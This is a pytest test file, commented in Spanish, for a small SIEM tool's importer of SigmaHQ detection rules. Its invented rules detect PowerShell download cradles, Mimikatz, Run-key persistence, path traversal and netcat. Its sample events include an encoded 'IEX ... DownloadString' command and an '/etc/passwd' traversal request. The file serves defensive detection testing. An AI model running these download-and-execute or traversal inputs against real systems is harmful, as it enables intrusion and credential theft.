"""Importación de SigmaHQ con un repositorio de prueba con la misma estructura y formato
que el real (reglas escritas para el test, no copiadas)."""

import json
import zipfile
from datetime import datetime, timezone
from pathlib import Path

import pytest
import yaml

from minisiem.engine import Engine
from minisiem.parsers import parse_line
from minisiem.parsers.windows import normalize_windows
from minisiem.rules import Sources, load_rules
from minisiem.sigma_import import Options, map_logsource, run_import, Skip

UTC = timezone.utc
T = datetime(2026, 10, 23, 12, 0, tzinfo=UTC)

RULES = {
    "rules/windows/process_creation/proc_creation_win_test_encoded.yml": """
title: Test - PowerShell oculto con parámetros abreviados
id: 11111111-0000-4000-8000-000000000001
status: test
author: test
logsource: {category: process_creation, product: windows}
detection:
    selection_img:
        Image|endswith: ['\\\\powershell.exe', '\\\\pwsh.exe']
    selection_cli:
        CommandLine|windash|contains|all: ['-nop', '-w hidden']
    condition: all of selection_*
falsepositives: [Unknown]
level: high
""",
    "rules/windows/process_creation/proc_creation_win_test_b64.yml": """
title: Test - IEX dentro de un comando en base64
id: 11111111-0000-4000-8000-000000000002
status: stable
logsource: {category: process_creation, product: windows}
detection:
    selection:
        CommandLine|base64offset|contains: 'IEX (New-Object Net.WebClient)'
    condition: selection
level: critical
""",
    "rules/windows/powershell/powershell_script/posh_ps_test_mimi.yml": """
title: Test - Invoke-Mimikatz en un bloque de script
id: 11111111-0000-4000-8000-000000000003
status: test
logsource: {product: windows, category: ps_script, definition: 'Script Block Logging must be enabled'}
detection:
    selection:
        ScriptBlockText|contains: 'Invoke-Mimikatz'
    condition: selection
level: high
""",
    "rules/windows/registry/registry_event/registry_event_test_run.yml": """
title: Test - Clave Run modificada
id: 11111111-0000-4000-8000-000000000004
status: test
logsource: {category: registry_event, product: windows}
detection:
    selection:
        TargetObject|contains: '\\\\CurrentVersion\\\\Run\\\\'
    filter_main_defender:
        Image|endswith: '\\\\MsMpEng.exe'
    condition: selection and not 1 of filter_main_*
level: medium
""",
    "rules/windows/builtin/taskscheduler/win_taskscheduler_test.yml": """
title: Test - Tarea programada registrada
id: 11111111-0000-4000-8000-000000000005
status: test
logsource: {product: windows, service: taskscheduler}
detection:
    selection:
        EventID: 106
    condition: selection
level: high
""",
    "rules/web/webserver_generic/web_test_traversal.yml": """
title: Test - Path traversal en servidor web
id: 11111111-0000-4000-8000-000000000006
status: test
logsource: {category: webserver}
detection:
    selection:
        cs-uri-query|contains: '/../../'
    filter:
        sc-status: 404
    condition: selection and not filter
fields: [c-ip, cs-uri-query]
level: high
""",
    "rules/linux/builtin/lnx_test_keywords.yml": """
title: Test - Usuario inexistente por SSH
id: 11111111-0000-4000-8000-000000000007
status: test
logsource: {product: linux, service: auth}
detection:
    keywords:
        - 'Failed password for invalid user'
    condition: keywords
level: high
""",
    "rules/windows/builtin/security/win_security_test_base.yml": """
title: Test - Fallo de login (base)
id: 11111111-0000-4000-8000-000000000008
name: test_failed_logon
status: test
logsource: {product: windows, service: security}
detection:
    selection:
        EventID: 4625
    condition: selection
level: high
---
title: Test - Muchos fallos de login
id: 11111111-0000-4000-8000-000000000009
status: test
correlation:
    type: event_count
    rules: [test_failed_logon]
    group-by: [IpAddress]
    timespan: 5m
    condition: {gte: 3}
level: high
""",
    # --- las que deben descartarse ---
    "rules/cloud/aws/cloudtrail/aws_test.yml": """
title: Test - AWS
id: 11111111-0000-4000-8000-000000000010
status: test
logsource: {product: aws, service: cloudtrail}
detection: {selection: {eventName: DeleteTrail}, condition: selection}
level: high
""",
    "rules/windows/process_creation/proc_creation_win_test_old.yml": """
title: Test - deprecated
id: 11111111-0000-4000-8000-000000000011
status: deprecated
logsource: {category: process_creation, product: windows}
detection: {selection: {Image|endswith: '\\\\a.exe'}, condition: selection}
level: high
""",
    "rules/windows/process_creation/proc_creation_win_test_count.yml": """
title: Test - agregación antigua
id: 11111111-0000-4000-8000-000000000012
status: test
logsource: {category: process_creation, product: windows}
detection: {selection: {Image|endswith: '\\\\a.exe'}, timeframe: 1m, condition: selection | count() > 5}
level: high
""",
    "rules/windows/process_creation/proc_creation_win_test_mod.yml": """
title: Test - modificador desconocido
id: 11111111-0000-4000-8000-000000000013
status: test
logsource: {category: process_creation, product: windows}
detection: {selection: {CommandLine|hexadecimal: 'abc'}, condition: selection}
level: high
""",
    "rules/linux/process_creation/proc_creation_lnx_test.yml": """
title: Test - auditd
id: 11111111-0000-4000-8000-000000000014
status: test
logsource: {category: process_creation, product: linux}
detection: {selection: {Image|endswith: '/nc'}, condition: selection}
level: high
""",
    "rules/windows/process_creation/proc_creation_win_test_exp.yml": """
title: Test - experimental
id: 11111111-0000-4000-8000-000000000015
status: experimental
logsource: {category: process_creation, product: windows}
detection: {selection: {Image|endswith: '\\\\b.exe'}, condition: selection}
level: high
""",
    "deprecated/windows/old.yml": "title: ignorada\nlogsource: {product: windows}\n",
    "tests/thor.yml": "no: es una regla\n",
}


@pytest.fixture(scope="module")
def repo(tmp_path_factory):
    root = tmp_path_factory.mktemp("sigma-repo")
    for rel, text in RULES.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text.lstrip(), encoding="utf-8")
    return root


def imported(tmp_path, source, **opts):
    rules = tmp_path / "rules"
    (rules / "propias").mkdir(parents=True)
    rep = run_import(str(source), rules, Options(**opts) if opts else None)
    rs = load_rules(Sources(rules, tmp_path / "lists", tmp_path / "exc"))
    return rep, rs, rules


def test_import_report_and_files(tmp_path, repo):
    rep, rs, rules = imported(tmp_path, repo)
    assert rep.imported == 7 and rep.correlations == 1
    sk = rep.skipped
    assert sk["aws/cloudtrail: fuente no soportada"] == 1
    assert sk["status deprecated"] == 1
    assert sk["condición con agregación (count) del formato antiguo"] == 1
    assert sk["modificador no soportado: hexadecimal"] == 1
    assert sk["linux/process_creation: requiere auditd o Sysmon para Linux"] == 1
    assert sk["status experimental (filtrado)"] == 1
    assert sk["level medium (filtrado)"] == 1                       # registry_event con min_level high
    f = rules / "sigmahq" / "windows" / "process_creation" / "proc_creation_win_test_b64.yml"
    text = f.read_text(encoding="utf-8")
    assert text.startswith("# Importada de SigmaHQ") and "Detection Rule License" in text
    enc = (rules / "sigmahq/windows/process_creation/proc_creation_win_test_encoded.yml").read_text(encoding="utf-8")
    assert "author: test" in enc                                   # la DRL exige conservar la atribución
    assert (rules / "sigmahq" / "LEEME.txt").exists()
    assert len(rs.rules) == 7 and len(rs.correlations) == 1


def test_mapping_of_logsource_and_fields(tmp_path, repo):
    _, rs, rules = imported(tmp_path, repo)
    by_id = {r.id: r for r in rs.rules}
    assert by_id["11111111-0000-4000-8000-000000000005"].logsource == {
        "product": "windows", "service": "microsoft-windows-taskscheduler/operational"}
    assert by_id["11111111-0000-4000-8000-000000000007"].logsource == {"product": "linux"}
    web = yaml.safe_load((rules / "sigmahq/web/webserver_generic/web_test_traversal.yml").read_text(encoding="utf-8"))
    assert web["detection"]["selection"] == {"url.original|contains": "/../../"}
    assert web["detection"]["filter"] == {"http.response.status_code": 404}
    assert web["fields"] == ["source.ip", "url.original"]


def ev_sysmon(eid, **data):
    return normalize_windows({"EventID": eid, "Channel": "Microsoft-Windows-Sysmon/Operational",
                              "Computer": "PC1", "TimeCreated": T.isoformat(), **data}, UTC)


def fired(rs, ev):
    return {a["rule"]["id"][-2:] for a in Engine(rs, UTC).process(ev)}


def test_imported_rules_fire_on_real_events(tmp_path, repo):
    import base64
    _, rs, _ = imported(tmp_path, repo, min_level="medium")
    # windash: -nop/-w escritos con barra
    assert fired(rs, ev_sysmon(1, Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                               CommandLine="powershell.exe /nop /w hidden -c x")) == {"01"}
    # base64offset en un comando de 4688 (sin Sysmon)
    payload = base64.b64encode(b"$x=1; IEX (New-Object Net.WebClient).DownloadString('http://a')").decode()
    ev = normalize_windows({"EventID": 4688, "Computer": "PC1", "TimeCreated": T.isoformat(),
                            "NewProcessName": r"C:\x\powershell.exe", "CommandLine": f"powershell -enc {payload}"}, UTC)
    assert "02" in fired(rs, ev)
    # PowerShell 4104
    ps = normalize_windows({"EventID": 4104, "Channel": "Microsoft-Windows-PowerShell/Operational",
                            "Computer": "PC1", "TimeCreated": T.isoformat(),
                            "ScriptBlockText": "function Invoke-Mimikatz { ... }"}, UTC)
    assert ps["log.category"] == "ps_script" and fired(rs, ps) == {"03"}
    # registry_event (alias) cubre Sysmon 13, y el filtro funciona
    run_key = r"HKU\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run\malo"
    assert fired(rs, ev_sysmon(13, Image=r"C:\x\a.exe", TargetObject=run_key)) == {"04"}
    assert fired(rs, ev_sysmon(13, Image=r"C:\x\MsMpEng.exe", TargetObject=run_key)) == set()
    # servicio de Windows traducido a canal
    ts = normalize_windows({"EventID": 106, "Channel": "Microsoft-Windows-TaskScheduler/Operational",
                            "Computer": "PC1", "TimeCreated": T.isoformat()}, UTC)
    assert fired(rs, ts) == {"05"}
    # servidor web con campos traducidos
    web = parse_line('1.2.3.4 - - [23/Oct/2026:12:00:00 +0000] "GET /a/../../etc/passwd HTTP/1.1" 400 1 "-" "x"',
                     "nginx", UTC, "web01")[0]
    assert fired(rs, web) == {"06"}
    web404 = parse_line('1.2.3.4 - - [23/Oct/2026:12:00:00 +0000] "GET /a/../../x HTTP/1.1" 404 1 "-" "x"',
                        "nginx", UTC, "web01")[0]
    assert fired(rs, web404) == set()
    # Linux por palabras clave (service auth -> cualquier log de Linux)
    lin = parse_line("Oct 23 12:00:00 srv sshd[1]: Failed password for invalid user oracle from 1.2.3.4 port 1 ssh2",
                     "syslog", UTC)[0]
    assert fired(rs, lin) == {"07"}


def test_imported_correlation(tmp_path, repo):
    _, rs, _ = imported(tmp_path, repo)
    eng = Engine(rs, UTC)
    ids = []
    for i in range(3):
        ev = normalize_windows({"EventID": 4625, "Channel": "Security", "Computer": "DC", "TimeCreated":
                                f"2026-10-23T12:00:0{i}Z", "IpAddress": "10.0.0.9", "TargetUserName": "x"}, UTC)
        ids += [a["rule"]["id"][-2:] for a in eng.process(ev)]
    assert ids.count("09") == 1 and "08" not in ids                 # la base no alerta sola


def test_reimport_replaces_folder_and_keeps_disabled(tmp_path, repo):
    rep, rs, rules = imported(tmp_path, repo)
    (rules / "disabled.txt").write_text("11111111-0000-4000-8000-000000000006\n")
    (rules / "sigmahq" / "extra_viejo.yml").write_text("title: x\n")
    run_import(str(repo), rules)
    assert not (rules / "sigmahq" / "extra_viejo.yml").exists()
    assert any(p.name.startswith("sigmahq-") for p in (rules / ".papelera").iterdir())
    rs = load_rules(Sources(rules))
    assert "11111111-0000-4000-8000-000000000006" not in {r.id for r in rs.rules}


def test_zip_source_and_filters(tmp_path, repo):
    z = tmp_path / "sigma_core.zip"
    with zipfile.ZipFile(z, "w") as zf:
        for rel in RULES:
            zf.write(repo / rel, f"sigma-r2026-10-01/{rel}")
    rep, rs, _ = imported(tmp_path, z, products={"linux"})
    assert rep.imported == 1 and rs.rules[0].id.endswith("07")
    before = sorted(p.relative_to(tmp_path) for p in (tmp_path / "rules").rglob("*"))
    dry = run_import(str(z), tmp_path / "rules", Options(min_level="medium"), dry_run=True)
    assert dry.imported == 8 and dry.correlations == 1
    assert sorted(p.relative_to(tmp_path) for p in (tmp_path / "rules").rglob("*")) == before


def test_map_logsource_cases():
    assert map_logsource({"product": "windows", "service": "sysmon"})[0] == {"product": "windows", "service": "sysmon"}
    assert map_logsource({"category": "dns"})[1]["query"] == "dns.question.name"
    assert map_logsource({"product": "apache", "category": "webserver"})[0] == {"category": "webserver"}
    assert map_logsource({"product": "windows"})[0] == {"product": "windows"}   # palabras clave en Windows
    assert map_logsource({"product": "windows", "category": "driver_load"})[0]["category"] == "driver_load"
    for bad in ({"product": "macos", "category": "process_creation"}, {"product": "linux", "service": "auditd"},
                {"product": "windows", "service": "ldap_debug"}, {"category": "proxy"}):
        with pytest.raises(Skip):
            map_logsource(bad)


def test_cli_sigma_import(tmp_path, repo, capsys):
    from minisiem.cli import main
    (tmp_path / "rules").mkdir()
    (tmp_path / "c.yaml").write_text(f"rules_dir: rules\nlists_dir: lists\nexceptions_dir: exc\n"
                                     f"database: siem.db\nassets_file: none.yml\n", encoding="utf-8")
    main(["-c", str(tmp_path / "c.yaml"), "sigma-import", str(repo), "--min-level", "medium"])
    out = capsys.readouterr().out
    assert "importadas 8 (+1 correlaciones)" in out and "activas: 8 reglas y 1 correlaciones" in out
